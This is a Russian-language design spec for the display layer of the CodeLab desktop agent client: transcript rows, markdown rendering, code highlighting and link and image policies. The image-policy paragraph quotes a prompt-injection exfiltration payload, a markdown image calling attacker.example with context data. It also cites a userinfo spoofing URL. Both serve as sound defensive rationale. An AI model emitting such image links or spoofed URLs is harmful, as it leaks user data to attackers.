# 12.3. Десктоп-приложение: отображение

> Часть предложения [«Dart-агент и клиенты CodeLab»](../dart-agent-and-clients.md). Status: Accepted. Исходные решения, связанные документы и порядок чтения — в оглавлении.

← [12.2. CLI: отображение и ввод](12-2-cli-display-and-input.md) · [Оглавление](../dart-agent-and-clients.md) · [12.4. Первый запуск и настройки](12-4-first-run-and-settings.md) →

## 12.3.1. Назначение

Раздел задаёт, как codelab-app показывает модель отображения из §12.1: markdown-ответы с
подсветкой кода (D-06), diff правок (D-07), мысли модели в сворачиваемом блоке (D-08), usage и
стоимость в статусе чата (D-09) и вложения в композере (D-12). Работа идёт после разделения
Cubit-ов (задача 5.9): app получает `SessionView` из `codelab_client_core` и только отображает его.
Логика проекции, построения hunks
(`LineDiff`, §12.1.3), строки инструмента (`ToolRowFormatter`, §12.1.6), usage и его форматирования
(`SessionView.usage`, `usage_format.dart`, §12.1.5) и выбора `ContentBlock` (`PromptContentBuilder.build`, §12.1.7)
остаётся в kit.

> **Уточнение 2026-11-11 (решение пользователя, change [`add-desktop-markdown`](../../../../openspec/changes/archive/2026-11-11-add-desktop-markdown/design.md), D1).** Markdown
> app разбирает не kit: ответ агента (`AgentTextItem.text`) рисует пакет `gpt_markdown` внутри
> `codelab_ui` (`lib/src/rendering/`) со своими builder'ами и темой из `FluentTheme`; подсветка —
> `val_highlight` за `CodeLabCodeHighlighter`. Модель `MarkdownDocument` и `IncrementalMarkdown`
> (§12.1.4) остаются для CLI (change `add-cli-markdown`). Альтернатива «свой разбор в kit, своя
> отрисовка блоков и `re_highlight`» — прежняя редакция этого раздела — отклонена пользователем
> после прототипа. Ниже строки, которые она меняет, помечены ссылкой на change; имена `Acp*`
> в остальных строках соответствуют нынешним `CodeLab*` кита.

Исходная точка в коде сегодня:

* `CodeLabTranscriptPanel` (`packages/flutter/codelab_ui/lib/src/organisms/codelab_transcript_panel.dart`)
  рисует `List<CodeLabTranscriptEntry>` через `ListView.separated`. Тело агента выводится одним
  `CodeLabText` без разметки. Мысли и ответ склеиваются в одинаковые записи «Agent»
  (`_StreamingChunkKind` в `shell_cubit.dart`).
* Вызов инструмента показывает `CodeLabToolCallSummary` (имя, статус, цель, деталь) и встроенную
  карточку одобрения `CodeLabTranscriptApproval`. У карточки есть только текстовый `diffSummary`.
* `CodeLabPromptComposer` принимает только текст, команды `/` и чипы опций конфигурации.
* В `pubspec.yaml` пакетов нет markdown, подсветки, drag&drop, чтения изображений из буфера и
  открытия ссылок. Из плагинов есть только `file_selector`, он остаётся в app.

Улучшения НЕ ДОЛЖНЫ ломать существующие возможности: очередь промптов (R-18), чек-лист плана
(R-19), палитру Cmd+K (R-20), вкладки сессий со статусом (R-21), выбор проекта (R-22), инспектор
и лог-вьюер (R-23), а также встроенные одобрения с автопрокруткой (D-01, D-02).

Раздел также задаёт карту экранов app и правила навигации между ними (A13), хронологию хода
(A14, D-22) и доску субагентов и фоновых задач (A15, D-25; в 1.0 — панель Agents v1). Макет всех экранов и граф навигации —
холст Claude Design «CodeLab Desktop — Feature UI/UX» (страница «Навигация и покрытие»); номера
экранов 01–27 ниже совпадают с номерами артбордов. Холст иллюстрирует этот раздел и §12.4; при
расхождении действует текст.

## 12.3.2. Контракт

**Размещение компонентов.** `codelab_ui` (ui_kit) содержит виджеты и собственные
презентационные модели без бизнес-логики и без зависимости от `codelab_client_core`. Feature
`workbench` содержит Cubit-ы, маппер kit → `codelab_ui` и обвязку с плагинами.

| Компонент | Пакет / путь | Слой | Ответственность |
|---|---|---|---|
| `AcpTranscriptRow` и наследники (сейчас `CodeLabTranscriptRow`) | `codelab_ui/lib/src/organisms/` | ui_kit | неизменяемые модели строк ленты; ответ агента — `CodeLabAgentTextRow(id, text, streaming)`, без модели markdown-блоков (`add-desktop-markdown`, D3) |
| `CodeLabTranscriptPanel` (расширен) | `codelab_ui/lib/src/organisms/` | ui_kit | виртуализированная лента строк, следование за хвостом, автопрокрутка к одобрению |
| `CodeLabMarkdown`, `CodeLabMarkdownConfig`, `CodeLabMarkdownScope`, `CodeLabCodeBlock` | `codelab_ui/lib/src/rendering/` | ui_kit | ответ агента через `gpt_markdown`: тема и builder'ы, созданные один раз; политика ссылок и изображений из app; код с подсветкой, языком и кнопкой копирования (`add-desktop-markdown`, D2–D4) |
| `AcpThoughtBlock` | `codelab_ui/lib/src/molecules/` | ui_kit | сворачиваемый блок мыслей |
| `AcpDiffView`, `AcpDiffViewerDialog` | `codelab_ui/lib/src/molecules/`, `organisms/` | ui_kit | unified и side-by-side, свёрнутый предпросмотр, полный просмотр в диалоге |
| `CodeLabSessionStatusBar`, `CodeLabSessionStatusData`, `CodeLabStatusSegment` | `codelab_ui/lib/src/molecules/codelab_session_status_bar.dart` | ui_kit | строка статуса под композером: модель, режим, токены хода, стоимость, контекст из готовых подписей, подсказок и тона; логики нет (change `add-usage-extension`, D11, D23 Т1) |
| `sessionStatusDataOf` | `apps/codelab_desktop/lib/features/workbench/application/ui_mappers.dart` | application | `SessionView` → `CodeLabSessionStatusData`: состав сегментов поверх функций форматирования kit (D24) |
| `AcpAttachmentChip`, композер с вложениями | `codelab_ui/lib/src/molecules/` | ui_kit | чипы, удаление, подсветка зоны сброса |
| `CodeLabCodeHighlighter`, `CodeLabCodeTheme` | `codelab_ui/lib/src/rendering/` | ui_kit | токенизация кода на `val_highlight` (синхронно или в isolate), кеш, палитры светлой и тёмной темы (`add-desktop-markdown`, D4) |
| `TranscriptRowMapper` | `apps/codelab_desktop/lib/features/workbench/application/ui_mappers.dart` | application | `SessionView` → `List<AcpTranscriptRow>` с переиспользованием неизменившихся строк |
| `isOpenableLink`, `isLoadableImage` | `apps/codelab_desktop/lib/core/platform/link_policy.dart` | infrastructure | политика ссылок (`http`, `https`, `mailto`) и изображений (только `https`) для ленты (`add-desktop-markdown`, D2, D5, D6) |
| `ActiveSessionCubit` (из 5.9) | `.../workbench/application/` | application | строки ленты и статус активной сессии |
| `TranscriptViewCubit` | `.../workbench/application/` | application | только UI-состояние: ручное раскрытие блоков, режим diff |
| `ComposerCubit` | `.../workbench/application/` | application | черновик и вложения по сессиям, лимиты, отправка через `SessionHandle.send` |
| `AttachmentIntake`, `ClipboardAttachmentReader`, `ExternalLinkOpener` | `apps/codelab_desktop/lib/core/platform/` | infrastructure | чтение файлов и буфера, MIME, открытие URL |
| `ComposerDropZone` | `.../workbench/presentation/widgets/` | presentation | обёртка над плагином drag&drop, передаёт только пути |
| `ProjectFilesCubit` (после MVP, D-13, §12.6.8; change `add-file-preview-and-tree`) | `apps/codelab_desktop/lib/features/project_files/application/` | application | раскрытые папки, плоский список видимых строк, просмотр, Following |
| `CodeLabFileTree`, `CodeLabFilePreview` (после MVP, §12.6.8) | `codelab_ui/lib/src/organisms/`, `models/` | ui_kit | виртуализированное дерево, просмотр с номерами строк (подсветка — `CodeLabCodeHighlighter` change `add-desktop-markdown`) |
| `ProjectFilesPane` (после MVP, §12.6.8) | `.../project_files/presentation/` | presentation | панель Files дока инструментов (A13, шаг 0): дерево сверху, просмотр снизу; «Insert as mention» и связь с `ComposerCubit` — после D-12 |
| `SessionSearchCubit` (после MVP, D-17, A12) | `.../workbench/application/` | application | владеет `SessionSearch` kit (§12.6.12): склейка ввода, фильтр даты, область, строки результатов |
| `AcpSessionSearchField`, `AcpSessionSearchResults`, `AcpSessionSearchRowData` (после MVP, A12) | `codelab_ui/lib/src/molecules/`, `organisms/`, `models/` | ui_kit | поле поиска с фильтрами даты и области; список результатов с подсветкой и сниппетами |
| `AppDestination`, `NavigationCubit` (A13) | `apps/codelab_desktop/lib/app/navigation/` | application | закрытый список экранов, текущий экран и вкладка инспектора, последняя страница настроек; переходы — только через Cubit |
| `CommandPaletteCubit` (A13, R-20) | `.../workbench/application/` | application | группы палитры: команды агента из `available_commands_update`, действия сессии, переходы, действия app; нечёткий поиск |
| `AcpTurnTimeline`, `AcpTurnStepData` (после MVP, D-22, A14) | `codelab_ui/lib/src/organisms/`, `models/` | ui_kit | панель дока «Timeline»: шаги хода, раскрытие шага до его вызовов |
| `SubagentRowView`, `SessionView.subagents` (1.0, панель Agents v1, A15) | `codelab_client_core/lib/src/session/` | kit | список субагентов сессии из `_meta.codelab.subagent`, итога, дерева вызовов (`ToolCallItem.children`, `tail`, `subtreeCalls`), запросов потомков и владельцев пунктов списка; часы `ClientWorkspace(clock:)` для времени работающих (design.md change `add-subagents-and-tasks`, D33, D49 Т2–Т6) |
| панель Agents v1 и выбор строки по сессиям (1.0, A15) | `codelab_ui/lib/src/organisms/` (`CodeLabAgentsPane`, запрос показа строки в `CodeLabTranscriptPanel`); `.../workbench/presentation/` (виджет панели с тиком раз в секунду); выбор строки и запрос показа — в `TranscriptViewCubit` (`.../workbench/application/`) | ui_kit, presentation, application | строки субагентов, «Go to approval», «Show in transcript», дерево шагов выбранного потомка (design.md change `add-subagents-and-tasks`, D49 Т7–Т11) |
| `SubagentBoardCubit`, `JobBoardCubit` (после MVP, D-25, A15) | `.../workbench/application/` | application | снимки `_codelab/subagents/*` и `_codelab/jobs/*` через kit, действия «Stop», «Kill», «Output» |
| `AcpTaskBoard`, `AcpTaskRowData` (после MVP, D-25, A15) | `codelab_ui/lib/src/organisms/`, `models/` | ui_kit | таблицы субагентов и фоновых задач, панель транскрипта ребёнка только для чтения |

**Поток состояния.**

```mermaid
flowchart LR
    subgraph Kit["codelab_client_core (чистый Dart)"]
        SV["SessionView<br/>transcript, statusBar, queue"]
        PAD["PromptContentBuilder.build"]
    end
    subgraph App["codelab_desktop / application"]
        MAP["TranscriptRowMapper<br/>кеш по identical"]
        ASC["ActiveSessionCubit<br/>rows, status"]
        TVC["TranscriptViewCubit<br/>expansion, diffLayout"]
        CC["ComposerCubit<br/>draft, attachments"]
    end
    subgraph Infra["core/platform"]
        AI["AttachmentIntake"]
        CR["ClipboardAttachmentReader"]
        LO["ExternalLinkOpener"]
    end
    subgraph UI["codelab_ui + presentation"]
        TP["CodeLabTranscriptPanel"]
        SB["CodeLabSessionStatusBar"]
        PC["CodeLabPromptComposer + ComposerDropZone"]
    end
    SV --> MAP --> ASC --> TP
    ASC --> SB
    TVC --> TP
    PC -- "пути, вставка, выбор файлов" --> CC
    CC --> AI
    CC --> CR
    CC --> PAD
    CC -- "SessionHandle.send" --> Kit
    TP -- "onOpenLink" --> LO
```

**Состояния Cubit-ов.** Неизменяемые; `copyWith` и `==` опущены.

```dart
// apps/codelab_desktop/lib/features/workbench/application/active_session_cubit.dart
final class ActiveSessionState {
  final SessionId? sessionId;
  final int sourceRevision;                  // SessionView.revision, из которого построены rows
  final List<AcpTranscriptRow> rows;         // результат TranscriptRowMapper
  final CodeLabSessionStatusData? statusBar; // sessionStatusDataOf(SessionView) показываемой сессии (A7; change add-usage-extension, D23 Т1)
  // план, очередь, команды, опции конфигурации — как в 5.9, без изменений
}

// .../application/transcript_view_cubit.dart — только UI-состояние, по сессиям
final class TranscriptViewState {
  final Map<String, bool> expansionOverrides; // id строки мыслей/diff → выбор пользователя
  final AcpDiffLayoutPreference diffLayout;   // auto | unified | sideBySide
  final CodeLabViewMode viewMode;                 // существующий summary | normal | verbose
}

// .../application/composer_cubit.dart
final class ComposerState {
  final String draft;
  final List<DraftAttachment> attachments;   // порядок = порядок добавления
  final AttachmentIntakeStatus intake;       // idle | reading(count) — явный автомат, не bool
  final AttachmentNotice? notice;            // последнее отклонение с причиной, сбрасывается
  final PromptContentPlan? plan;             // последний PromptContentBuilder.build по вложениям
}

final class DraftAttachment {
  final String id;                           // локальный, для ключей чипов
  final PromptAttachment source;             // FileAttachment | ImageAttachment, §12.1
  final PromptAttachmentView? view;          // plan.attachments[i]: вид и предупреждения; null — идёт расчёт
}
```

Предупреждения и вид вложения — типы kit (`AttachmentKindView`, `AttachmentWarningKind`,
§12.1.1); app своих не вводит.

Состояние раскрытия хранится в `TranscriptViewCubit`, а не в `State` виджета. Строки
виртуализированного списка уничтожаются при уходе с экрана, поэтому `State` виджета теряет выбор
пользователя. Это UI-состояние, а не состояние сессии. Оно не попадает в kit и не
сохраняется между запусками.

**Публичные API виджетов `codelab_ui`.**

```dart
// Строки ленты. Каждая строка неизменяема; равенство — по id и ревизии содержимого.
sealed class AcpTranscriptRow { String get id; }
final class AcpUserRow extends AcpTranscriptRow {
  final String text; final List<AcpAttachmentChipData> attachments; // только чтение
}
// Ответ агента — одна строка с исходным текстом; markdown разбирает gpt_markdown внутри
// CodeLabMarkdown (change add-desktop-markdown, D1, D3). Строка на блок (AcpAgentBlockRow)
// и «Копировать ответ» не вводятся.
final class CodeLabAgentTextRow extends AcpTranscriptRow {
  final String text;             // AgentTextItem.text
  final bool streaming;          // последний ответ идущего хода, вычисляет маппер
}
final class AcpThoughtRow extends AcpTranscriptRow {
  final String text;             // ThoughtItem.text как есть: мысли не размечаются (§12.1.2, шаг 7)
  final bool streaming; final Duration? duration;   // ThoughtItem.duration
}
final class AcpToolCallRow extends AcpTranscriptRow {
  final AcpToolRowData header;              // из ToolRowView (§12.1.6): glyph, label, detail, elapsed, secondary
  final AcpToolStatus status;               // зеркало ToolCallStatusView, для подписи доступности
  final List<AcpDiffData> diffs;            // из ToolDiffContent.diff (DiffView)
  final List<String>? terminalTail;         // ToolTerminalContent.output.tail
  final String? spillPath;                  // ToolTextContent.spill.path: только текст с копированием
  final CodeLabTranscriptApproval? approval;    // существующий тип, без изменений
}
final class AcpNoticeRow extends AcpTranscriptRow { final CodeLabTone tone; final String text; }

class CodeLabTranscriptPanel extends StatefulWidget {
  const CodeLabTranscriptPanel({
    required List<AcpTranscriptRow> rows,
    Map<String, bool> expansionOverrides = const {},
    ValueChanged<({String rowId, bool expanded})>? onExpansionChanged,
    AcpDiffLayoutPreference diffLayout = AcpDiffLayoutPreference.auto,
    CodeLabViewMode viewMode = CodeLabViewMode.normal,
    String emptyLabel = 'No transcript yet',
    Key? key,
  });
  /// Переходный конструктор: старые CodeLabTranscriptEntry → строки (для превью и тестов).
  factory CodeLabTranscriptPanel.entries({required List<CodeLabTranscriptEntry> entries, ...});
}

// codelab_ui/lib/src/rendering/ (change add-desktop-markdown, D2–D4)
class CodeLabMarkdown extends StatelessWidget {
  const CodeLabMarkdown({required String text, bool streaming = false, Key? key});
}
// Политика app над лентой; без scope ссылки и изображения неактивны.
class CodeLabMarkdownScope extends InheritedWidget {
  final bool Function(Uri) canOpenLink; final ValueChanged<Uri> onOpenLink;
  final bool Function(Uri) canLoadImage; final ImageProvider Function(Uri) imageFor;
  final Set<String> shownImages; final ValueChanged<String> onShowImage;
}
class CodeLabCodeBlock extends StatefulWidget {
  const CodeLabCodeBlock({required String code, String? language, bool closed = true, Key? key});
}
class AcpThoughtBlock extends StatelessWidget {
  const AcpThoughtBlock({required AcpThoughtRow row, required bool expanded,
      required ValueChanged<bool> onToggle, Key? key});
}
class AcpDiffView extends StatelessWidget {
  const AcpDiffView({required AcpDiffData diff, required AcpDiffPresentation presentation,
      AcpDiffLayoutPreference layout = AcpDiffLayoutPreference.auto,
      VoidCallback? onOpenFull, ValueChanged<bool>? onToggle, Key? key});
}
enum AcpDiffPresentation { summaryLine, preview, full }
enum AcpDiffLayoutPreference { auto, unified, sideBySide }

// Как реализовано change add-usage-extension (D11, D23 Т1): готовые подписи, подсказки и тон,
// без сырых счётчиков — числа и «~» форматирует маппер app функциями kit (D24).
class CodeLabSessionStatusBar extends StatelessWidget {
  const CodeLabSessionStatusBar({required CodeLabSessionStatusData data, Key? key});
}
class CodeLabSessionStatusData {
  final String? modelLabel; final String? modeLabel;      // из опций сессии
  final CodeLabStatusSegment? usage;                      // токены хода или «usage: —»; null — нет сегмента
  final CodeLabStatusSegment? cost;                       // «$0.0041 · session $1.20», «—»
  final CodeLabStatusSegment? context;                    // «85% context · compaction soon»
  final bool busy;                                        // индикатор вместо usage и cost
}
class CodeLabStatusSegment {
  final String label; final String? tooltip;              // tooltip == null — Tooltip не создаётся
  final CodeLabTone tone;                                 // neutral по умолчанию
}

// Композер: новые параметры, существующие не меняются.
//   attachments: List<AcpAttachmentChipData>, onRemoveAttachment: ValueChanged<String>,
//   onPickFiles: VoidCallback?, onPasteAttachment: Future<bool> Function()?,
//   isDropHovering: bool, isReadingAttachments: bool
final class AcpAttachmentChipData {
  final String id; final String label; final String sizeLabel;
  final AcpAttachmentKind kind;            // image | file
  final AcpAttachmentDeliveryLabel delivery; // image | embedded | link | pathText | notSent (= AttachmentKindView)
  final List<String> warnings;             // готовые подписи AttachmentWarningKind
  final Uint8List? thumbnail;              // только для изображений, уменьшенная копия
}
```

Ключи для тестов: `transcript-row-<id>`, `thought-toggle-<id>`, `diff-open-full-<id>`,
`code-copy-<rowId>-<n>` (`n` — номер блока кода в ответе), `status-bar-usage`, `status-bar-cost`, `status-bar-context`,
`composer-attachment-chip-<id>`, `composer-attachment-remove-<id>`, `composer-attach-button`,
`composer-drop-zone`; после MVP (§12.6.8) — `tool-pane-files`, `tool-toggle-files`,
`file-tree-row-<relativePath>`, `file-tree-show-ignored`, `file-preview`,
`file-preview-path`, `file-preview-copy-path`, `file-preview-secret-warning`, `file-preview-following`, `tool-row-open-file-<toolCallId>`.

**Порты платформы.**

```dart
// apps/codelab_desktop/lib/core/platform/attachment_intake.dart
abstract interface class AttachmentIntake {
  /// Нормализует пути (realpath), отклоняет папки и нечитаемые файлы. Содержимое не читает:
  /// тип по сигнатуре, лимиты и блоки определяет PromptContentBuilder.build через AttachmentFiles.
  Future<List<IntakeResult>> readPaths(List<String> paths);
  Future<List<String>> pickFiles();               // file_selector.openFiles
}
abstract interface class ClipboardAttachmentReader {
  /// Изображение (→ ImageAttachment) или список файлов (→ FileAttachment(origin: clipboard));
  /// null — в буфере только текст.
  Future<List<PromptAttachment>?> read();
}
abstract interface class ExternalLinkOpener {
  Future<bool> open(Uri uri);                      // только http, https, mailto; url_launcher
}
sealed class IntakeResult {}
final class IntakeAccepted extends IntakeResult { final FileAttachment attachment; }
final class IntakeRejected extends IntakeResult { final String path;
  final IntakeRejectReason reason; }               // directory | unreadable
```

Реализация `AttachmentFiles` (порт kit, §12.1.1) в app — та же, что в CLI, из `codelab_client_io`:
app на десктопе может зависеть от `dart:io`-пакетов.

## 12.3.3. Алгоритмы

**A1. Маппинг ленты с переиспользованием строк.** `TranscriptRowMapper.map(SessionView view,
List<AcpTranscriptRow> previous)` вызывается на каждую новую `revision`.

1. Для каждого `TranscriptItem` маппер ищет в кеше `Expando<List<AcpTranscriptRow>>` строки,
   построенные из того же экземпляра (`identical`). Kit не пересоздаёт неизменившиеся элементы и
   закреплённые блоки markdown (VIEW-11, §12.1.2, шаг 8). Поэтому при стриме попадание в кеш
   идёт по всей ленте, кроме последнего элемента.
2. `AgentTextItem` → одна `CodeLabAgentTextRow(id, text, streaming)`; `streaming` — последний
   элемент идущего хода. Разбор и кеш блоков — внутри `gpt_markdown` (A2, A3). Прежний вариант —
   строка `AcpAgentBlockRow` на каждый блок `markdown.blocks` с id `<itemId>#<blockIndex>` —
   отменён решением пользователя 2026-11-11 (change `add-desktop-markdown`, D1, D3).
3. `ThoughtItem` → одна `AcpThoughtRow`. `ToolCallItem` → `AcpToolCallRow`: заголовок — из
   `ToolRowFormatter.format(item, now: clock.now(), cwd: …)` (`ToolRowView`), статус — из
   `ToolCallStatusView`, diff — из каждого `ToolDiffContent.diff`, хвост терминала — из
   `ToolTerminalContent.output`, путь выноса — из `ToolTextContent.spill` (файл лежит на машине
   агента, app его не открывает и не читает; строка показывает «полный вывод: <путь>» с кнопкой
   копирования), одобрение — из существующего маппинга `CodeLabTranscriptApproval`. `NoticeItem` →
   `AcpNoticeRow`. `UserItem` → `AcpUserRow` с чипами только для чтения из
   `UserItem.attachments` (`PromptAttachmentView`).
4. Если ни одна строка не изменилась (тот же список по `identical`), Cubit не эмитит состояние.
   Работа маппера на один chunk — O(число блоков хвоста), а не O(длины ленты).

**A2. Отрисовка при стриме: стабильный префикс и хвост.**

```mermaid
sequenceDiagram
    participant K as "codelab_client_core"
    participant M as "TranscriptRowMapper"
    participant C as "ActiveSessionCubit"
    participant L as "CodeLabTranscriptPanel"
    participant G as "GptMarkdown (rendering/)"
    participant H as "CodeLabCodeHighlighter"
    K->>M: "SessionView rev N, текст ответа вырос"
    M->>C: "rows: прежние строки, новая строка ответа"
    C->>L: "emit"
    L->>G: "тот же CodeLabMarkdownConfig, новый text"
    G->>G: "закрытые сегменты из кеша, хвост заново"
    Note over G: "незакрытый блок кода — codeBuilder(closed: false), моноширинно"
    K->>M: "rev N+1, ограда закрыта"
    M->>C: "rows"
    C->>L: "emit"
    L->>G: "text"
    G->>H: "codeBuilder(closed: true): tryHighlightSync для малого кода"
    H-->>G: "токены или null"
    G->>H: "highlight в isolate для большого кода"
    H-->>G: "токены, блок перерисован один раз"
```

1. `CodeLabTranscriptPanel` строит `ListView.builder` с `ValueKey(row.id)` и
   `findChildIndexCallback`. Вставка строк выше не пересоздаёт `State` нижних строк.
2. Ответ рисует `GptMarkdown(text, isStreaming: streaming, animation: none)`. Пакет делит
   документ на сегменты верхнего уровня и кеширует виджет каждого; при дописывании текста
   перестраивается только хвост. Кеш работает, только если тема (`GptMarkdownThemeData`),
   builder'ы и `htmlTags` — те же объекты между сборками: пакет сравнивает их по identity, а
   новая тема на каждой сборке перестраивает все закрытые блоки (в прототипе — в 3–4 раза
   медленнее). Поэтому `CodeLabMarkdownConfig` создаётся один раз на тему Fluent и хранится в
   `State` ленты, builder'ы — его поля; политика app приходит через `CodeLabMarkdownScope` и
   читается из `context`, не пересоздавая конфигурацию (change `add-desktop-markdown`, D3).
   `SliverGptMarkdown` не используется: лента — `ListView.builder` строк.
3. Незакрытый блок кода (`codeBuilder` с `closed == false`) выводится моноширинным текстом без
   подсветки (DSK-6). Таблица до строки-разделителя — абзац (так разбирает пакет).
4. Частоту обновлений ограничивает kit: не больше одной публикации за кадр (§9.10, шаг 8; на
   2026-11-11 склейка не реализована, Flutter всё равно строит не больше одного кадра).
   Дополнительно Cubit склеивает эмиты в `SchedulerBinding.scheduleFrameCallback`. Это
   ограничение только на границе отображения (`streaming.md`, §15), события не теряются.
5. Следование за хвостом. Если перед обновлением список был в пределах 80 px от низа
   (существующий `_autoScrollBottomThreshold`), после кадра он прокручивается к низу без анимации.
   Если пользователь прокрутил вверх, позиция не меняется и появляется кнопка
   «К последнему сообщению». Существующая анимированная автопрокрутка к новому ожидающему
   одобрению сохраняется без изменений.

**A3. Markdown.** Ответ агента разбирает и рисует пакет `gpt_markdown` внутри
`codelab_ui/lib/src/rendering/`; app markdown не разбирает (DSK-2; решение пользователя
2026-11-11, change `add-desktop-markdown`, D1–D9). Пакет вызывается без Material-предка, поэтому
всё, что он по умолчанию берёт из Material, заменено своими builder'ами:

| Элемент | Отображение |
|---|---|
| тема | `GptMarkdownThemeData` из `FluentTheme` (типографика, `accentColor`, `resources`), без `Theme.of` Material |
| заголовки, абзац, курсив, жирный, зачёркнутый, inline-код, цитата, таблица, черта | разметка пакета со стилями темы; inline-код — моноширинный шрифт на `resources.cardBackgroundFillColorSecondary` |
| списки задач | `checkboxBuilder` → Fluent `Checkbox` только для чтения (встроенный флажок без Material-предка падает, issue #154 пакета) |
| блок кода | `codeBuilder` → `CodeLabCodeBlock`: подпись языка вне выделения (`SelectionContainer.disabled`), кнопка «Copy», подсветка (A4); встроенная подсветка пакета не используется — в тёмной теме Fluent она светлая |
| ссылка | `inlineLinkBuilder` и `linkBuilder` по `url` из пакета (не по тексту, как `onLinkTap`); правила ниже |
| изображение | `imageBuilder` всегда переопределён — без него пакет сам грузит PNG и SVG; правила ниже |
| HTML | `html: false`: теги показываются текстом как написаны, `<img>` и `<a>` не становятся элементами |
| формулы | только `\(…\)` и `\[…\]` (`val_latex_flutter`, без сети); `$` — обычный символ (`useDollarSignsForLatex: false`) |

Выделение текста — `SelectableRegion` из `package:flutter/widgets.dart` с собственными
`TextSelectionControls` без ручек и миксином `TextSelectionHandleControls`
(`_NoHandleSelectionControls`; без миксина `contextMenuBuilder` не вызывается и показывается
меню Material) вокруг строки ответа, а не `SelectionArea`: `SelectionArea` и его
меню принадлежат Material, а кит без Material-предка (change `add-desktop-markdown`, D4, D8, D10).
Копирование — Cmd/Ctrl+C; правый клик — своё меню Fluent «Copy» и «Select all» через
`contextMenuBuilder` (решение пользователя 2026-11-11). Ответ не является остановкой Tab
(`FocusNode(skipTraversal: true)`). Ограничение пакета: при копировании через несколько блоков
между ними нет перевода строки. Кнопка «Copy» блока кода кладёт в буфер исходный код без ограды;
номер блока в ключе `code-copy-<rowId>-<n>` даёт лёгкий сканер оград в `rendering/`, потому что
builder пакета номера не получает (D4). Ответ с вложенностью цитат и списков глубже
`kMaxMarkdownNestingDepth` пакету не передаётся и показывается моноширинным текстом: глубокая
вложенность даёт Stack Overflow в сборке пакета (D14). Запись в буфер — обычное действие
пользователя на границе presentation (`platform-integration.md`, §29). «Копировать ответ» и
выделение через несколько строк ленты не вводятся (change `add-desktop-markdown`, решение Q5).

Политика ссылок. Решение принимает app (`isOpenableLink` в `core/platform/link_policy.dart`) и
передаёт через `CodeLabMarkdownScope` стабильными функциями (tear-off Cubit, функции верхнего
уровня), `shownImages` неизменяемо. Адрес с userinfo (`https://good.com@evil.com`) не активен;
`mailto` открывается только с адресатами и `subject`, остальные параметры отбрасываются; ссылка —
`TextSpan`, который переносится с абзацем (`WidgetSpan` отклонён), подсказка — свой оверлей
Fluent, до 2048 символов. Адреса локальной сети не отличаются от прочих — риск CSRF к локальным
сервисам принят пользователем 2026-11-11 (решения пользователя, change `add-desktop-markdown`). Активна ссылка `http` или `https` с непустым хостом либо `mailto` с
адресом: подчёркнутый `accentColor`, полный адрес в подсказке (управляющие, bidi- и невидимые символы
экранированы `escapeForDisplay`, change `add-desktop-markdown`, D5). Клик сразу вызывает `onOpenLink` → `CodeLabShellCubit.openExternalLink` →
повторная проверка схемы → `ExternalLinkOpener.open` (`url_launcher`). Окна подтверждения нет —
решение пользователя 2026-11-11 (прежняя редакция предлагала окно с «Открыть» и «Копировать»).
Прочие схемы (`file:`, `javascript:`, `data:`, `vscode:`, `xmpp:`), protocol-relative адреса и
относительные пути — обычный текст. Журнал — компонент `workbench`, схема, хост (до 255 символов), исход, без пути и query. Агент не может
открыть URL сам: открытие всегда начинается с клика пользователя (`platform-integration.md`,
§35).

Политика изображений (VIEW-12, DSK-7). Изображение не загружается без явного действия
пользователя: автозагрузка — канал утечки через prompt injection
(`![](https://attacker.example/?d=<данные из контекста>)`). По умолчанию — заглушка «Image» с
хостом и именем файла (пакет не передаёт `alt` в `imageBuilder`; подпись тоже проходит
`escapeForDisplay`) и полным адресом в подсказке.
Кнопка «Show image» — только для `https` с хостом (`isLoadableImage`); после клика app
загружает картинку через `ResizeImage` 1440×1440 с `fit` (против декомпрессионной бомбы), тело
≤ 32 МБ, каждый редирект проверяется `isLoadableImage` (на `http` не принимается); адрес с
userinfo не загружается. Выбор хранится в `TranscriptViewCubit` по
строке и адресу на время запуска.

**A4. Подсветка кода.** `CodeLabCodeHighlighter` на движке `val_highlight` (чистый Dart, приходит
с `gpt_markdown`; change `add-desktop-markdown`, D4). Токены — плоский список `(start, end, CodeLabTokenClass)` со смещениями по всему коду, а не по строкам. В фоновый isolate (`Isolate.spawn` с `kill` по таймауту 5 с) уходит только `(язык, код)`, обратно — тот же простой список; объектов Flutter между isolate нет.

| Размер кода | Режим |
|---|---|
| ≤ 300 строк, ≤ 16 Ki code units и каждая строка ≤ 150 code units | синхронно в кадре построения (типичная стоимость заметно ниже бюджета кадра) |
| ≤ 5000 строк, ≤ 256 Ki code units и каждая строка ≤ 1000 code units | фоновый isolate (`Isolate.spawn` с `kill` по таймауту 5 с); до результата — моноширинный текст без цвета, затем одна перерисовка |
| больше | без подсветки; для diff (A5) — свёрнуто, полный просмотр в диалоге с виртуализированным списком строк; блок кода в ответе показывается целиком без подсветки (сворачивание и диалог не входят в change `add-desktop-markdown`) |

Ограничения после ревью итерации 3 (change `add-desktop-markdown`, D4): (1) порог и по самой длинной строке: синхронно — только если каждая строка ≤ 150 code units, в фоне — ≤ 1000, длиннее — без подсветки; причина — `val_highlight` на `RegExp` с возвратами квадратичен по длине строки (swift `'#' * 16000` — 4,6 с в UI isolate, csharp `'$' * n` так же; обещание линейности в README пакета не подтверждается); пороги сняты по замеру AOT второго круга ревью безопасности: строка 300 символов давала до 73 мс синхронно (swift `#`), 2000 — до 7,8 с в фоне, то есть за таймаутом; пороги 16 и 256 КиБ — это code units (`*MaxChars`); (2) фоновая токенизация идёт в фоновый isolate (`Isolate.spawn` с `kill` по таймауту 5 с), а не в `compute`: `compute` нельзя прервать, и зависший на возвратах `RegExp` изолят жил бы до конца процесса; задачи в полёте дедуплицируются по ключу `(язык, код)`; по таймауту код остаётся без подсветки, отчёт содержит язык и `timeout` (`AGENTS.md` §12: операция, переживающая владельца, ограничена); исходы «таймаут» и «сбой» запоминаются негативной записью кеша по `(язык, код)` как «без подсветки» — повтор не запускает изолят и не шлёт новый отчёт; (3) границы токенов, попавшие внутрь суррогатной пары, сдвигаются на границу пары — грамматики работают без флага unicode, и иначе отрисовка падает с `ArgumentError: string is not well-formed UTF-16`; (4) LRU ограничен и числом записей (256), и суммарным бюджетом около 8 Mi единиц: code unit кода — 1 единица, токен — 20 (оценка памяти ~40 байт на токен против 1–2 байт на code unit); (5) подпись языка проходит `escapeForDisplay` (D5) и обрезается до 32 символов с многоточием.

